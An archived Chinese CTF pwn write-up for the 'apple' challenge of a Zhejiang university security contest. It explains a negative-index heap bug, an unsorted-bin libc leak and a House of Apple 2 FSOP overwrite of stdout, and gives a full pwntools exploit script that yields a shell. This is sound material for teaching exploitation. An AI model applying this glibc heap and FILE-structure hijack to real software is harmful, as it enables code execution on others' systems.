---
title: 第七届浙江省大学生网络与信息安全竞赛 初赛 - apple
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2025/02/20/apple
published_at: '2025-02-20'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- CTF
- pwn
- House of Apple 2
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:75d72711fe64e7690ff461dc51ef3d9551c7798f4a36076b0106d1029134af38
---

> **原文标题**：第七届浙江省大学生网络与信息安全竞赛 初赛 - apple
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2025/02/20/apple>
> **发布日期**：2025-02-20 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件属性

| 属性 | 值 |
| --- | --- |
| Arch | amd64 |
| RELRO | Full |
| Canary | on |
| NX | on |
| PIE | on |
| strip | yes |
| libc | 2.35-0ubuntu3.8 |

## 解题思路

可以任意堆块分配，且idx可以小于0。添加堆块时无法写入内容，只有1次edit。

首先分配大堆块并释放，利用unsorted bin的特性获取libcbase，然后分配`idx=12`的堆块，
这样`sizes[-8] == (int)notes[12]`，方便等一下利用。最后edit选择-8号堆块，即`stdout`，
然后我们就可以编辑`stdout`的内容。

![bss](./images/01.webp)

参照House of Apple 2调整`_IO_2_1_stdout_`的内容，使其能在退出时调用
`system(' sh;')`，然后编辑完成后程序返回，触发FSOP，执行命令拿shell。

## EXPLOIT

```iseeu
from pwn import *
context.terminal = ['tmux','splitw','-h']
context.arch = 'amd64'
GOLD_TEXT = lambda x: f'\x1b[33m{x}\x1b[0m'
EXE = './apple'

def payload(lo: int):
    global sh
    if lo:
        sh = process(EXE)
        if lo & 2:
            gdb.attach(sh, 'b *$rebase(0x15e7)')
    else:
        sh = remote('139.155.126.78', 39262)
    libc = ELF('/home/Rocket/glibc-all-in-one/libs/2.35-0ubuntu3.8_amd64/libc.so.6')
    main_arena = 0x21ac80

    def add(idx: int, size: int):
        sh.sendafter(b'choice', p32(1))
        sh.sendafter(b'index', p32(idx))
        sh.sendafter(b'long', p32(size))

    def delete(idx: int):
        sh.sendafter(b'choice', p32(2))
        sh.sendafter(b'index', p32(idx))

    def show(idx: int) -> bytes:
        sh.sendafter(b'choice', p32(3))
        sh.sendafter(b'index', p32(idx))
        sh.recvuntil(b'>>>\n')
        return sh.recvuntil(b"1. ", True)

    def edit(idx: int, cont: bytes):
        sh.sendafter(b'choice', p32(4))
        sh.sendafter(b'index', p32(idx, sign=True))
        sh.sendafter(b'>>>\n', cont)

    add(0, 0x410)
    add(1, 0x20)
    delete(0)
    libcBase = u64(show(0)[:6] + b'\0\0') - main_arena - 0x60 # unsorted bin offset
    libc.address = libcBase
    success(GOLD_TEXT(f"Leak libcBase: {libcBase:#x}"))
    add(12, 0x20) # now -8 has size

    fakeFile = flat({
        0x0:    b'  sh;',
        0x28:   1,
        0x68:   libc.symbols['system'],
        0xa0:   libc.symbols['_IO_2_1_stdout_'],
        0xd8:   libc.symbols['_IO_wfile_jumps'],
        0xe0:   libc.symbols['_IO_2_1_stdout_'],
        }, filler=b'\0')
    edit(-8, fakeFile)

    sh.clean()
    sh.interactive()
    sh.close()
```

![flag](./images/02.webp)

## 参考

[House of apple 一种新的glibc中IO攻击方法 (2)](https://bbs.kanxue.com/thread-273832.htm)
